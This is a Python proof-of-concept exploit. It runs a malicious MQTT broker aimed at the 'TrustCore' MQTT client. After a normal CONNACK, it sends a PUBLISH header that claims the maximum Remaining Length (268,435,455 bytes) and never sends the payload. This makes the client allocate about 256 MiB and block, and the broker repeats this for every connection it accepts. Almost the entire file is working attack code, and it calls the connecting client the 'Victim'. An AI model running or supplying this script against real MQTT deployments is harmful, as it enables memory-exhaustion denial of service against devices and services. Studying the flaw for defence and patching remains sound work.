#!/usr/bin/env python3
"""Exploit the unbounded maxPacketSize default to exhaust client memory.

The TrustCore MQTT client never caps maxPacketSize unless the application sets
it explicitly. As soon as it sees a Remaining Length field it mallocs a buffer
of that size, even if the packet never finishes. This stub broker waits for a
CONNECT, replies with a well-formed CONNACK, and immediately streams a PUBLISH
header whose Remaining Length is set to the MQTT maximum (268,435,455 bytes).
Only the header is transmitted; the client nevertheless allocates ~256 MiB and
blocks waiting for a payload that never arrives.
"""
from __future__ import annotations

import argparse
import socket
import sys
from typing import Tuple

CONNACK_OK = bytes([0x20, 0x02, 0x00, 0x00])
# 0x30 (PUBLISH QoS0) + Remaining Length 0x0FFFFFFF encoded as 0xFF 0xFF 0xFF 0x7F
MALICIOUS_PUBLISH_HEADER = bytes([0x30, 0xFF, 0xFF, 0xFF, 0x7F])


def accept_and_starve(server: socket.socket) -> None:
    client, address = server.accept()
    with client:
        peer = f"{address[0]}:{address[1]}"
        print(f"[*] Victim connected from {peer}")
        try:
            client.settimeout(2.0)
            client.recv(4096)  # swallow CONNECT
        except socket.timeout:
            pass
        client.sendall(CONNACK_OK)
        print("[*] Sending 256 MiB PUBLISH header - payload will never follow")
        client.sendall(MALICIOUS_PUBLISH_HEADER)
        # Keep the TCP window open so the victim keeps the allocation alive
        client.settimeout(5.0)
        try:
            while True:
                chunk = client.recv(1)
                if not chunk:
                    break
        except socket.timeout:
            pass


def main() -> None:
    parser = argparse.ArgumentParser(description="Force TrustCore MQTT client to malloc 256 MiB per connection")
    parser.add_argument("--host", default="0.0.0.0", help="address to bind (default: %(default)s)")
    parser.add_argument("--port", type=int, default=1883, help="TCP port to bind (default: %(default)s)")
    args = parser.parse_args()

    with socket.socket(socket.AF_INET6 if ":" in args.host else socket.AF_INET, socket.SOCK_STREAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((args.host, args.port))
        server.listen(5)
        print(f"[+] Listening on {args.host}:{args.port}")
        try:
            while True:
                accept_and_starve(server)
        except KeyboardInterrupt:
            print("\n[!] Stopping server", file=sys.stderr)


if __name__ == "__main__":
    main()
